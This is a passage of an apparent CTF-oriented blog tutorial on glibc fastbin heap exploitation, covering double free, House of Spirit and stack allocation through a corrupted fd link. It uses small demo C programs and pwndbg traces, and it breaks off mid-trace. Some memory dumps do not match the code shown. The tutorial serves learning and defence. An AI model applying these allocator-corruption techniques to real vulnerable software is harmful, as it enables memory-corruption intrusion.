---
title: "Fastbin Attacks"
description: ""
pubDatetime: 2026-03-29 13:27:03
tags: ["Pwn","Heap","Fastbin"]
categories: ["Heap"]
---

## Introduction
Fastbin attacks are a family of techniques that rely on how fast bins work. The examples here assume two conditions.

- A bug such as a heap overflow or use-after-free lets the program change the contents of a chunk.
- The chunk falls in the fastbin size range.

The examples cover four variants.
- Fastbin Double Free
- House of Spirit
- Alloc to Stack
- Arbitrary Alloc

The first two focus on what happens when `free` receives a real or fabricated chunk and a later allocation reuses it. The other two focus on changes to the `fd` link that influence which address `malloc` returns.

## How fast bins work
A fast bin is a singly linked list of released chunks. Releasing a fastbin chunk leaves the `prev_inuse` bit of the following chunk set.
```c
#include <stdio.h>
#include <stdlib.h>

int main(void)
{
    void *chunk1,*chunk2,*chunk3;
    chunk1=malloc(0x10);
    chunk2=malloc(0x10);

    free(chunk1);
    // free(chunk2);
    free(chunk1);
    return 0;
}
```

Before `free`
```shell
0x602000:   0x0000000000000000  0x0000000000000041 <=== chunk1
0x602010:   0x0000000000000000  0x0000000000000000
0x602020:   0x0000000000000000  0x0000000000000000
0x602030:   0x0000000000000000  0x0000000000000000
0x602040:   0x0000000000000000  0x0000000000000041 <=== chunk2
0x602050:   0x0000000000000000  0x0000000000000000
0x602060:   0x0000000000000000  0x0000000000000000
0x602070:   0x0000000000000000  0x0000000000000000
0x602080:   0x0000000000000000  0x0000000000000041 <=== chunk3
0x602090:   0x0000000000000000  0x0000000000000000
0x6020a0:   0x0000000000000000  0x0000000000000000
0x6020b0:   0x0000000000000000  0x0000000000000000
0x6020c0:   0x0000000000000000  0x0000000000020f41 <=== top chunk
After free
0x602000:   0x0000000000000000  0x0000000000000041 <=== chunk1
0x602010:   0x0000000000000000  0x0000000000000000
0x602020:   0x0000000000000000  0x0000000000000000
0x602030:   0x0000000000000000  0x0000000000000000
0x602040:   0x0000000000000000  0x0000000000000041 <=== chunk2
0x602050:   0x0000000000602000  0x0000000000000000
0x602060:   0x0000000000000000  0x0000000000000000
0x602070:   0x0000000000000000  0x0000000000000000
0x602080:   0x0000000000000000  0x0000000000000041 <=== chunk3
0x602090:   0x0000000000602040  0x0000000000000000
0x6020a0:   0x0000000000000000  0x0000000000000000
0x6020b0:   0x0000000000000000  0x0000000000000000
0x6020c0:   0x0000000000000000  0x0000000000020f41 <=== top chunk
```
The fastbin list in `main_arena` now points to chunk 3. Chunks 3, 2, and 1 form a singly linked list.
```shell
Fastbins[idx=2, size=0x30,ptr=0x602080]
===>Chunk(fd=0x602040, size=0x40, flags=PREV_INUSE)
===>Chunk(fd=0x602000, size=0x40, flags=PREV_INUSE)
===>Chunk(fd=0x000000, size=0x40, flags=PREV_INUSE)
```

## Fast bin double free
A fastbin double free can leave multiple entries for the same chunk. Several allocations can then return the same block, leaving several pointers to one object. If the callers interpret the data differently, the result resembles type confusion.

Two details explain the behavior in this allocator version.
1. Releasing a fastbin chunk leaves the next chunk’s `prev_inuse` bit set.
2. The double-free check in `free` compares the chunk only with the list head referenced by `main_arena`. It does not scan the rest of the list.
```c
/* Another simple check: make sure the top of the bin is not the
       record we are going to add (i.e., double free).  */
    if (__builtin_expect (old == p, 0))
      {
        errstr = "double free or corruption (fasttop)";
        goto errout;
}
```

We can see the check in the following example.

```c
#include <stdio.h>
#include <stdlib.h>

int main(void)
{
    void *chunk1,*chunk2,*chunk3;
    chunk1=malloc(0x10);
    chunk2=malloc(0x10);

    free(chunk1);
    free(chunk1);
    return 0;
}
```
`_int_free` detected a fastbin double free.
```shell
*** Error in `./tst': double free or corruption (fasttop): 0x0000000002200010 ***
======= Backtrace: =========
/lib/x86_64-linux-gnu/libc.so.6(+0x777e5)[0x7fbb7a36c7e5]
/lib/x86_64-linux-gnu/libc.so.6(+0x8037a)[0x7fbb7a37537a]
/lib/x86_64-linux-gnu/libc.so.6(cfree+0x4c)[0x7fbb7a37953c]
./tst[0x4005a2]
/lib/x86_64-linux-gnu/libc.so.6(__libc_start_main+0xf0)[0x7fbb7a315830]
./tst[0x400499]
======= Memory map: ========
00400000-00401000 r-xp 00000000 08:01 1052570                            /home/Ox9A82/tst/tst
00600000-00601000 r--p 00000000 08:01 1052570                            /home/Ox9A82/tst/tst
00601000-00602000 rw-p 00001000 08:01 1052570                            /home/Ox9A82/tst/tst
02200000-02221000 rw-p 00000000 00:00 0                                  [heap]
7fbb74000000-7fbb74021000 rw-p 00000000 00:00 0
7fbb74021000-7fbb78000000 ---p 00000000 00:00 0
7fbb7a0df000-7fbb7a0f5000 r-xp 00000000 08:01 398790                     /lib/x86_64-linux-gnu/libgcc_s.so.1
7fbb7a0f5000-7fbb7a2f4000 ---p 00016000 08:01 398790                     /lib/x86_64-linux-gnu/libgcc_s.so.1
7fbb7a2f4000-7fbb7a2f5000 rw-p 00015000 08:01 398790                     /lib/x86_64-linux-gnu/libgcc_s.so.1
7fbb7a2f5000-7fbb7a4b5000 r-xp 00000000 08:01 415688                     /lib/x86_64-linux-gnu/libc-2.23.so
7fbb7a4b5000-7fbb7a6b5000 ---p 001c0000 08:01 415688                     /lib/x86_64-linux-gnu/libc-2.23.so
7fbb7a6b5000-7fbb7a6b9000 r--p 001c0000 08:01 415688                     /lib/x86_64-linux-gnu/libc-2.23.so
7fbb7a6b9000-7fbb7a6bb000 rw-p 001c4000 08:01 415688                     /lib/x86_64-linux-gnu/libc-2.23.so
7fbb7a6bb000-7fbb7a6bf000 rw-p 00000000 00:00 0
7fbb7a6bf000-7fbb7a6e5000 r-xp 00000000 08:01 407367                     /lib/x86_64-linux-gnu/ld-2.23.so
7fbb7a8c7000-7fbb7a8ca000 rw-p 00000000 00:00 0
7fbb7a8e1000-7fbb7a8e4000 rw-p 00000000 00:00 0
7fbb7a8e4000-7fbb7a8e5000 r--p 00025000 08:01 407367                     /lib/x86_64-linux-gnu/ld-2.23.so
7fbb7a8e5000-7fbb7a8e6000 rw-p 00026000 08:01 407367                     /lib/x86_64-linux-gnu/ld-2.23.so
7fbb7a8e6000-7fbb7a8e7000 rw-p 00000000 00:00 0
7ffcd2f93000-7ffcd2fb4000 rw-p 00000000 00:00 0                          [stack]
7ffcd2fc8000-7ffcd2fca000 r--p 00000000 00:00 0                          [vvar]
7ffcd2fca000-7ffcd2fcc000 r-xp 00000000 00:00 0                          [vdso]
ffffffffff600000-ffffffffff601000 r-xp 00000000 00:00 0                  [vsyscall]
```
In the second run, freeing chunk 2 after chunk 1 changes the list head to chunk 2. A second release of chunk 1 then goes undetected by this check.
```c
#include <stdio.h>

int main(void)
{
    void *chunk1,*chunk2,*chunk3;
    chunk1=malloc(0x10);
    chunk2=malloc(0x10);

    free(chunk1);
    free(chunk2);
    free(chunk1);
    return 0;
}
```
![First call to free, chunk 1](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/figure/fastbin_free_chunk1.png)
![Second call to free, chunk 2](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/figure/fastbin_free_chunk2.png)
![Third call to free, chunk 1](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/figure/fastbin_free_chunk3.png)

After the second release, the `fd` link in chunk 1 points to chunk 2 instead of being null. Changing that link through an alias affects where a later fastbin allocation lands.
The example starts with `main_arena → chunk1 → chunk2 → chunk1`. After the first call to `malloc` returns chunk 1, the example changes its forward link to refer to `bss_chunk` in the BSS. The output shows that a later allocation lands there.
```c
#include <stdio.h>
#include <stdlib.h>

typedef struct _chunk
{
    long long pre_size;
    long long size;
    long long fd;
    long long bk;
} CHUNK,*PCHUNK;

CHUNK bss_chunk;

int main(void)
{
    void *chunk1,*chunk2,*chunk3;
    void *chunk_a,*chunk_b;

    bss_chunk.size=0x21;
    chunk1=malloc(0x10);
    chunk2=malloc(0x10);

    free(chunk1);
    free(chunk2);
    free(chunk1);

    chunk_a=malloc(0x10);
    *(long long *)chunk_a=&bss_chunk;
    malloc(0x10);
    malloc(0x10);
    chunk_b=malloc(0x10);
    printf("%p",chunk_b);
    return 0;
}
```
The printed address belongs to the BSS object declared as `CHUNK bss_chunk`.
Here’s the corresponding check in `_int_malloc`.
```
if (__builtin_expect (fastbin_index (chunksize (victim)) != idx, 0))
    {
      errstr = "malloc(): memory corruption (fast)";
    errout:
      malloc_printerr (check_action, errstr, chunk2mem (victim));
      return NULL;
}
```
A fastbin double free gives multiple pointers access to the same storage. One pointer can change important fields used through another or cause behavior similar to type confusion. If a modified forward link passes the allocator’s checks, an allocation can land at a chosen address and expose that memory to writes.

## House of Spirit

### Description

The idea is to place a simulated fastbin chunk at the **desired address** and observe what the allocator returns after freeing it.

The following checks determine whether the allocator accepts the chunk into the corresponding bin.

- The `IS_MMAPPED` bit must be clear because `free` handles mapped chunks separately.
- The address must satisfy `MALLOC_ALIGN_MASK`.
- The size must be aligned and within the fastbin range.
- The next chunk’s size must be greater than `2 * SIZE_SZ` and smaller than `av->system_mem`.
- The same chunk cannot already be at the head of its fast bin. That would trigger the double-free check.

Let’s look at the relevant parts of `free` to see why each check matters.

### Why?

1. Why must `IS_MMAPPED` be clear?

```c
if (chunk_is_mmapped(p)) {
    // Handle memory-mapped chunks separately.
    munmap_chunk(p);
    return;
}
```
With the bit set, `free` treats the chunk as an `mmap` allocation and calls `munmap_chunk` to return it to the operating system. The chunk never enters a fast bin.

2. Why must the address be aligned?

```c
if (__glibc_unlikely(!aligned_OK(p))) {
    errstr = "free(): invalid pointer";
    goto errout;
}
```

The allocator expects chunk addresses to meet its alignment requirement, typically 16 bytes here. A misaligned pointer cannot be a valid result of `malloc`, so `free` rejects it.

3. Why do the size class and alignment matter?

```c
if ((unsigned long)(size) <= (unsigned long)(get_max_fast())) { ... }
if (__glibc_unlikely(size < MINSIZE || !aligned_OK(size))) { ... }
```

1. **Size class.** Only chunks at or below `get_max_fast()` (typically `0x80` here) qualify. Larger chunks follow a different path with additional checks.
2. **Alignment.** The allocator uses aligned sizes to locate neighboring chunks.

4. Why check the size of the next chunk?

```c
nextchunk = chunk_at_offset(p, size);
if (__builtin_expect(chunksize_nomask(nextchunk) <= 2 * SIZE_SZ, 0)
    || __builtin_expect(chunksize(nextchunk) >= av->system_mem, 0)) {
    errstr = "free(): invalid next size (fast)";
    goto errout;
}
```
`free` checks that the neighboring size is plausible.
1. A size of `2 * SIZE_SZ` or less leaves too little room for valid chunk metadata.
2. A size at or above `av->system_mem` is implausibly large for the arena.

5. Why does a repeated free fail?

```c
if (__builtin_expect(old == p, 0)) {
    errstr = "double free or corruption (fasttop)";
    goto errout;
}
```

Fast bins are LIFO lists. To catch immediate double frees, the allocator compares the chunk being freed with the one at the top of the list. A match indicates a second release of the same address.

### Example
Here’s an example from how2heap.
```c
#include <stdio.h>
#include <stdlib.h>

int main()
{
    fprintf(stderr, "This file demonstrates the house of spirit attack.\n");

    fprintf(stderr, "Calling malloc() once so that it sets up its memory.\n");
    malloc(1);

    fprintf(stderr, "We will now overwrite a pointer to point to a fake 'fastbin' region.\n");
    unsigned long long *a;
    // This has nothing to do with fastbinsY (do not be fooled by the 10) - fake_chunks is just a piece of memory to fulfil allocations (pointed to from fastbinsY)
    unsigned long long fake_chunks[10] __attribute__ ((aligned (16)));

    fprintf(stderr, "This region (memory of length: %lu) contains two chunks. The first starts at %p and the second at %p.\n", sizeof(fake_chunks), &fake_chunks[1], &fake_chunks[7]);

    fprintf(stderr, "This chunk.size of this region has to be 16 more than the region (to accomodate the chunk data) while still falling into the fastbin category (<= 128 on x64). The PREV_INUSE (lsb) bit is ignored by free for fastbin-sized chunks, however the IS_MMAPPED (second lsb) and NON_MAIN_ARENA (third lsb) bits cause problems.\n");
    fprintf(stderr, "... note that this has to be the size of the next malloc request rounded to the internal size used by the malloc implementation. E.g. on x64, 0x30-0x38 will all be rounded to 0x40, so they would work for the malloc parameter at the end. \n");
    fake_chunks[1] = 0x40; // this is the size

    fprintf(stderr, "The chunk.size of the *next* fake region has to be sane. That is > 2*SIZE_SZ (> 16 on x64) && < av->system_mem (< 128kb by default for the main arena) to pass the nextsize integrity checks. No need for fastbin size.\n");
        // fake_chunks[9] because 0x40 / sizeof(unsigned long long) = 8
    fake_chunks[9] = 0x1234; // nextsize

    fprintf(stderr, "Now we will overwrite our pointer with the address of the fake region inside the fake first chunk, %p.\n", &fake_chunks[1]);
    fprintf(stderr, "... note that the memory address of the *region* associated with this chunk must be 16-byte aligned.\n");
    a = &fake_chunks[2];

    fprintf(stderr, "Freeing the overwritten pointer.\n");
    free(a);

    fprintf(stderr, "Now the next malloc will return the region of our fake chunk at %p, which will be %p!\n", &fake_chunks[1], &fake_chunks[2]);
    fprintf(stderr, "malloc(0x30): %p\n", malloc(0x30));
}
```

This was the output.

```shell
# ctf @ 0553ead0ea6b in ~/CTF-Workspace/fastbin-attack/House_Of_Spirit [7:12:32]
$ ./house_of_spirit
This file demonstrates the house of spirit attack.
Calling malloc() once so that it sets up its memory.
We will now overwrite a pointer to point to a fake 'fastbin' region.
This region (memory of length: 80) contains two chunks. The first starts at 0x7ffe74bcceb8 and the second at 0x7ffe74bccee8.
This chunk.size of this region has to be 16 more than the region (to accomodate the chunk data) while still falling into the fastbin category (<= 128 on x64). The PREV_INUSE (lsb) bit is ignored by free for fastbin-sized chunks, however the IS_MMAPPED (second lsb) and NON_MAIN_ARENA (third lsb) bits cause problems.
... note that this has to be the size of the next malloc request rounded to the internal size used by the malloc implementation. E.g. on x64, 0x30-0x38 will all be rounded to 0x40, so they would work for the malloc parameter at the end.
The chunk.size of the *next* fake region has to be sane. That is > 2*SIZE_SZ (> 16 on x64) && < av->system_mem (< 128kb by default for the main arena) to pass the nextsize integrity checks. No need for fastbin size.
Now we will overwrite our pointer with the address of the fake region inside the fake first chunk, 0x7ffe74bcceb8.
... note that the memory address of the *region* associated with this chunk must be 16-byte aligned.
Freeing the overwritten pointer.
Now the next malloc will return the region of our fake chunk at 0x7ffe74bcceb8, which will be 0x7ffe74bccec0!
malloc(0x30): 0x7ffe74bccec0
```


### Working through the example

This walkthrough uses a simplified version of hollk’s example.

```c
//gcc -g hollk1.c -o hollk1
#include <stdio.h>
#include <stdlib.h>

int main()
{
    malloc(1);
    unsigned long long *a;
    unsigned long long fake_chunks[10] __attribute__ ((aligned (16)));
    fprintf(stderr, "This region (memory of length: %lu) contains two chunks. The first starts at %p and the second at %p.\n", sizeof(fake_chunks), &fake_chunks[1], &fake_chunks[7]);
    fake_chunks[1] = 0x40; // this is the size
    fake_chunks[9] = 0x1234; // nextsize
    fprintf(stderr, "Now we will overwrite our pointer with the address of the fake region inside the fake first chunk, %p.\n", &fake_chunks[1]);
    a = &fake_chunks[2];
    fprintf(stderr,"%p\n",&a); // Print the address of the pointer variable.
    free(a);
    fprintf(stderr, "Now the next malloc will return the region of our fake chunk at %p, which will be %p!\n", &fake_chunks[1], &fake_chunks[2]);
    fprintf(stderr, "malloc(0x30): %p\n", malloc(0x30));
    puts("hollk"); // Convenient breakpoint for inspecting the result.
}
```
Here’s what happens in the example.
1. `malloc(1)` requests a single byte.
2. The program declares a `long long` pointer `a` and a `long long` array `fake_chunks[10]`. The attribute `__attribute__ ((aligned (16)))` specifies a minimum alignment in bytes. A member with stricter alignment requirements can raise that minimum. See [CSDN – Byte Alignment in C](https://blog.csdn.net/21aspnet/article/details/6729724).
3. It prints the address of element 1, assigns the address of element 2 to `a`, and frees `a`.
4. It prints the addresses of elements 1 and 2.
5. It requests another `0x30` bytes.

The details are easier to see in memory. I compiled with GCC’s `-g` option and stopped at line 11, after the declarations of `a` and `fake_chunks`, to inspect the array’s address.

```shell
pwndbg> b 11
Breakpoint 1 at 0x4006fb: file hollk1.c, line 11.
pwndbg> r
Starting program: /home/ctf/CTF-Workspace/fastbin-attack/House_Of_Spirit/hollk1
This region (memory of length: 80) contains two chunks. The first starts at 0x7ffe41cb9f58 and the second at 0x7ffe41cb9f88.
```
The address of `fake_chunks[1]` is `0x7ffe41cb9f58`, so the array starts at `0x7ffe41cb9f50`. Let’s examine that address.
```shell
pwndbg> x/20gx 0x7ffe41cb9f50
0x7ffe41cb9f50: 0x0000000000000001 [0]      0x00007ffe41cb9fd0 [1]
0x7ffe41cb9f60: 0x0000763bc9d6b168 [2]      0x00000000000000f0 [3]
0x7ffe41cb9f70: 0x0000000000000001 [4]      0x000000000040082d [5]
0x7ffe41cb9f80: 0x00007ffe41cb9fae [6]      0x0000000000000000 [7]
0x7ffe41cb9f90: 0x00000000004007e0 [8]      0x00000000004005b0 [9]
```
At line 13, the program has stored `0x40` and `0x1234` in `fake_chunks[1]` and `fake_chunks[9]`. Here’s the resulting layout.
```shell
pwndbg> x/20gx 0x7ffeff4880a0
0x7ffeff4880a0: 0x0000000000000001 [0]     0x0000000000000040 [1]
0x7ffeff4880b0: 0x00007209fec5b168 [2]     0x00000000000000f0 [3]
0x7ffeff4880c0: 0x0000000000000001 [4]     0x000000000040082d [5]
0x7ffeff4880d0: 0x00007ffeff4880fe [6]     0x0000000000000000 [7]
0x7ffeff4880e0: 0x00000000004007e0 [8]     0x0000000000001234 [9]
```
Why those two elements? The array represents a simulated chunk. In this dump, `0x7ffeff4880a0` is the position of `prev_size`, and the word at `0x7ffeff4880a8` holds the size `0x40`. Recall the five checks. Three of them apply here.

1. The mapped-chunk flag is clear.
2. The address is aligned.
3. The size is aligned and falls in the fastbin range.

The words at `0x7ffeff4880b0` through `0x7ffeff4880d8` make up a `0x30`-byte data area. The example treats `0x1234` in `fake_chunks[9]` as the following size field, bringing us to the next check.
- The next size must lie between `2 * SIZE_SZ` and `av->system_mem`.

> **Build differences.** The range `0x7ffeff4880b0` through `0x7ffeff4880d8` in this trace corresponds to `0x7fffffffdf90` through `0x7fffffffdfb8` in hollk’s example. The trace comes from a 64-bit binary, while the discussion assumes a 32-bit build with `-m32`. For a chunk size of `0x40`, the expected address of the next chunk was `0x7ffeff4880e0`. The trace does not resolve this discrepancy.

At line 16, `a` now holds the address of `fake_chunks[2]`, which corresponds to the data pointer in the simulated chunk. Let’s print the address of `a` itself.
```shell
pwndbg> c
Continuing.
Now we will overwrite our pointer with the address of the fake region inside the fake first chunk, 0x7ffc62569c48.
0x7ffc62569c38 (address of a)
```
It’s one pointer-width before the simulated chunk.
```shell
pwndbg> x/20gx 0x7ffc62569c38 - 0x8
0x7ffc62569c30: 0x0000000000000000                0x00007ffc62569c50 pointer a -> 0x000070eb5dba3168
0x7ffc62569c40: 0x0000000000000001 prev_size      0x0000000000000040 size
0x7ffc62569c50: 0x000070eb5dba3168                0x00000000000000f0 data
0x7ffc62569c60: 0x0000000000000001                0x000000000040082d data
0x7ffc62569c70: 0x00007ffc62569c9e                0x0000000000000000 data
0x7ffc62569c80: 0x00000000004007e0                0x0000000000001234 next_size
```
The word at `0x7ffc62569c38` holds the data pointer. On the way to line 18, the program frees `a` and prints the addresses of `fake_chunks[1]` and `fake_chunks[2]`. I inspected the bins and then stopped at line 19 to check the new `0x30`-byte allocation.
```shell
pwndbg> c
Continuing.
malloc(0x30): 0x7ffcf28551b0

Breakpoint 2, main () at hollk1.c:19
19          puts("hollk"); // Convenient breakpoint for inspecting the result.
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
─────────────────────────────────[ REGISTERS / show-flags on / show-compact-regs off ]──────────────────────────────────
*RAX  0x1d
 RBX  0x0
 RCX  0x733a608793c0 (__write_nocancel+7) ◂— cmp rax, -0xfff
 RDX  0x733a60b48770 (_IO_stdfile_2_lock) ◂— 0x0
 RDI  0x2
 RSI  0x7ffcf2852b00 ◂— 'malloc(0x30): 0x7ffcf28551b0\nrn the region of our fake chunk at 0x7ffcf28551a8, which will be 0x7ffcf28551b0!\n1a8.\nf28551d8.\n'
 R8   0x733a60d66700 ◂— 0x733a60d66700
*R9   0x1d
 R10  0x0
 R11  0x246
 R12  0x4005b0 (_start) ◂— xor ebp, ebp
 R13  0x7ffcf28552e0 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7ffcf2855200 —▸ 0x4007e0 (__libc_csu_init) ◂— push r15
 RSP  0x7ffcf2855190 ◂— 0x1
*RIP  0x4007b0 (main+266) ◂— mov edi, 0x4009a9
 EFLAGS 0x206 [ cf PF af zf sf IF df of ]
──────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────
   0x400797 <main+241>    mov    rax, qword ptr [rip + 0x2008c2] <stderr@@GLIBC_2.2.5>
   0x40079e <main+248>    mov    esi, 0x400997
   0x4007a3 <main+253>    mov    rdi, rax
   0x4007a6 <main+256>    mov    eax, 0
   0x4007ab <main+261>    call   fprintf@plt                      <fprintf@plt>

 ► 0x4007b0 <main+266>    mov    edi, 0x4009a9
   0x4007b5 <main+271>    call   puts@plt                      <puts@plt>

   0x4007ba <main+276>    mov    eax, 0
   0x4007bf <main+281>    mov    rsi, qword ptr [rbp - 8]
   0x4007c3 <main+285>    xor    rsi, qword ptr fs:[0x28]
   0x4007cc <main+294>    je     main+301                      <main+301>
───────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────
In file: /home/ctf/CTF-Workspace/fastbin-attack/House_Of_Spirit/hollk1.c
   14     a = &fake_chunks[2];
   15     fprintf(stderr,"%p\n",&a); // Print the address of the pointer variable.
   16     free(a);
   17     fprintf(stderr, "Now the next malloc will return the region of our fake chunk at %p, which will be %p!\n", &fake_chunks[1], &fake_chunks[2]);
   18     fprintf(stderr, "malloc(0x30): %p\n", malloc(0x30));
 ► 19     puts("hollk"); // Convenient breakpoint for inspecting the result.
   20 }
───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7ffcf2855190 ◂— 0x1
01:0008│     0x7ffcf2855198 —▸ 0x7ffcf28551b0 ◂— 0x0
02:0010│     0x7ffcf28551a0 ◂— 0x1
03:0018│     0x7ffcf28551a8 ◂— 0x40 /* '@' */
04:0020│     0x7ffcf28551b0 ◂— 0x0
05:0028│     0x7ffcf28551b8 ◂— 0xf0
06:0030│     0x7ffcf28551c0 ◂— 0x1
07:0038│     0x7ffcf28551c8 —▸ 0x40082d (__libc_csu_init+77) ◂— add rbx, 1
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0         0x4007b0 main+266
   1   0x733a607a2840 __libc_start_main+240
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> bin
fastbins
empty
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg>
```
The address returned by `malloc(0x30)` is on the stack.

### Takeaway
**The allocator interprets the surrounding bytes as a chunk header and returns the corresponding data address.** That explains how the stack address in this example became an allocation.

The diagram shows the sequence.
![](./images/fastbin-attack/hospirit/House%20of%20Spirit%20Memory%20Layout.PNG)

## Allocating on the stack
In a fast bin, `fd` links each chunk to the next one. If a corrupted link leads to the stack, an allocation can overlap sensitive stack data, including return addresses.

### Example
I’ll call the simulated chunk on the stack `stack_chunk`. The example changes a fastbin link to point to it and observes the result.
```c
#include <stdio.h>
#include <stdlib.h>

typedef struct _chunk
{
    long long pre_size;
    long long size;
    long long fd;
    long long bk;
} CHUNK, *PCHUNK;

int main(void)
{
    CHUNK stack_chunk;
    void *chunk1;
    void *chunk_a;

    // Set the size field of the simulated stack chunk.
    stack_chunk.size = 0x21;  // 32 bytes, a fastbin size on this 64-bit build.
    // The remaining fields are unused or overwritten.

    // Allocate a fastbin-sized chunk.
    chunk1 = malloc(0x10);  // 0x20 bytes including the header.

    // Free it into the fast bin.
    free(chunk1);

    // The forward link now refers to the stack object.
    *(long long *)chunk1 = (long long)&stack_chunk;

    // The first allocation returns the original chunk1.
    malloc(0x10);

    // The second allocation returns data in stack_chunk.
    chunk_a = malloc(0x10);

    // Print the results.
    printf("Address returned in chunk_a: %p\n", chunk_a);
    printf("Address of stack_chunk: %p\n", &stack_chunk);
    printf("Allocation on the stack: %s\n", 
           (char *)chunk_a == (char *)&stack_chunk + 0x10 ? "yes" : "no");
    // chunk_a points to user data. The header starts 0x10 bytes earlier.

    return 0;
}
```
Here’s the trace.
```shell
pwndbg> n
29          *(long long *)chunk1 = (long long)&stack_chunk;
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
─────────────────────────────────[ REGISTERS / show-flags on / show-compact-regs off ]──────────────────────────────────
*RAX  0x0
 RBX  0x0
*RCX  0x7440b23deb00 (__memalign_hook) —▸ 0x7440b209fea0 (memalign_hook_ini) ◂— push r12
*RDX  0x0
*RDI  0xffffffff
*RSI  0x7440b23deb28 (main_arena+8) —▸ 0x20503000 ◂— 0x0
*R8   0x20503010 ◂— 0x0
*R9   0x0
*R10  0x8b8
*R11  0x7440b209e540 (free) ◂— push r13
 R12  0x400530 (_start) ◂— xor ebp, ebp
 R13  0x7fff8cde19a0 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fff8cde18c0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
 RSP  0x7fff8cde1880 —▸ 0x20503010 ◂— 0x0
*RIP  0x40065f (main+57) ◂— lea rdx, [rbp - 0x30]
 EFLAGS 0x202 [ cf pf af zf sf IF df of ]
──────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────
   0x400653 <main+45>    mov    rax, qword ptr [rbp - 0x40]
   0x400657 <main+49>    mov    rdi, rax
   0x40065a <main+52>    call   free@plt                      <free@plt>

 ► 0x40065f <main+57>    lea    rdx, [rbp - 0x30]
   0x400663 <main+61>    mov    rax, qword ptr [rbp - 0x40]
   0x400667 <main+65>    mov    qword ptr [rax], rdx
   0x40066a <main+68>    mov    edi, 0x10
   0x40066f <main+73>    call   malloc@plt                      <malloc@plt>

   0x400674 <main+78>    mov    edi, 0x10
   0x400679 <main+83>    call   malloc@plt                      <malloc@plt>

   0x40067e <main+88>    mov    qword ptr [rbp - 0x38], rax
───────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────
In file: /home/ctf/CTF-Workspace/fastbin-attack/Alloc_to_Stack/example1.c
   24
   25     // Free it into the fast bin.
   26     free(chunk1);
   27
   28     // The forward link now refers to the stack object.
 ► 29     *(long long *)chunk1 = (long long)&stack_chunk;
   30
   31     // The first allocation returns the original chunk1.
   32     malloc(0x10);
   33
   34     // The second allocation returns data in stack_chunk.
───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7fff8cde1880 —▸ 0x20503010 ◂— 0x0
01:0008│     0x7fff8cde1888 —▸ 0x40074d (__libc_csu_init+77) ◂— add rbx, 1
02:0010│     0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
03:0018│     0x7fff8cde1898 ◂— 0x21 /* '!' */
04:0020│     0x7fff8cde18a0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
05:0028│     0x7fff8cde18a8 —▸ 0x400530 (_start) ◂— xor ebp, ebp
06:0030│     0x7fff8cde18b0 —▸ 0x7fff8cde19a0 ◂— 0x1
07:0038│     0x7fff8cde18b8 ◂— 0x355e8484b10ddc00
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0         0x40065f main+57
   1   0x7440b203a840 __libc_start_main+240
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> bin
fastbins
0x20: 0x20503000 ◂— 0x0
unsortedbin
empty
smallbins
empty
largebins
empty
pwndbg> x/8gx 0x20503000
0x20503000:     0x0000000000000000      0x0000000000000021
0x20503010:     0x0000000000000000      0x0000000000000000
0x20503020:     0x0000000000000000      0x0000000000020fe1
0x20503030:     0x0000000000000000      0x0000000000000000
pwndbg> n
32          malloc(0x10);
LEGEND: STACK | HEAP | CODE | DATA | RWX | RODATA
─────────────────────────────────[ REGISTERS / show-flags on / show-compact-regs off ]──────────────────────────────────
*RAX  0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 RBX  0x0
 RCX  0x7440b23deb00 (__memalign_hook) —▸ 0x7440b209fea0 (memalign_hook_ini) ◂— push r12
*RDX  0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 RDI  0xffffffff
 RSI  0x7440b23deb28 (main_arena+8) —▸ 0x20503000 ◂— 0x0
 R8   0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
 R9   0x0
 R10  0x8b8
 R11  0x7440b209e540 (free) ◂— push r13
 R12  0x400530 (_start) ◂— xor ebp, ebp
 R13  0x7fff8cde19a0 ◂— 0x1
 R14  0x0
 R15  0x0
 RBP  0x7fff8cde18c0 —▸ 0x400700 (__libc_csu_init) ◂— push r15
 RSP  0x7fff8cde1880 —▸ 0x20503010 —▸ 0x7fff8cde1890 —▸ 0x7fff8cde18be ◂— 0x400700355e /* '^5' */
*RIP  0x40066a (main+68) ◂— mov edi, 0x10
 EFLAGS 0x202 [ cf pf af zf sf IF df of ]
──────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────
   0x400657 <main+49>    mov    rdi, rax
   0x40065a <main+52>    call   free@plt                      <free@plt>

   0x40065f <main+57>    lea    rdx, [rbp - 0x30]
   0x400663 <main+61>    mov    rax, qword ptr [rbp - 0x40]
   0x400667 <main+65>    mov    qword ptr [rax], rdx
 ► 0x40066a <main+68>    mov    edi, 0x10
   0x40066f <main+73>    call   malloc@plt                      <malloc@plt>

   0x400674 <main+78>    mov    edi, 0x10
   0x400679 <main+83>    call   malloc@plt                      <malloc@plt>

   0x40067e <main+88>    mov    qword ptr [rbp - 0x38], rax
   0x400682 <main+92>    mov    rax, qword ptr [rbp - 0x38]
───────────────────────────────────────────────────[ SOURCE (CODE) ]────────────────────────────────────────────────────
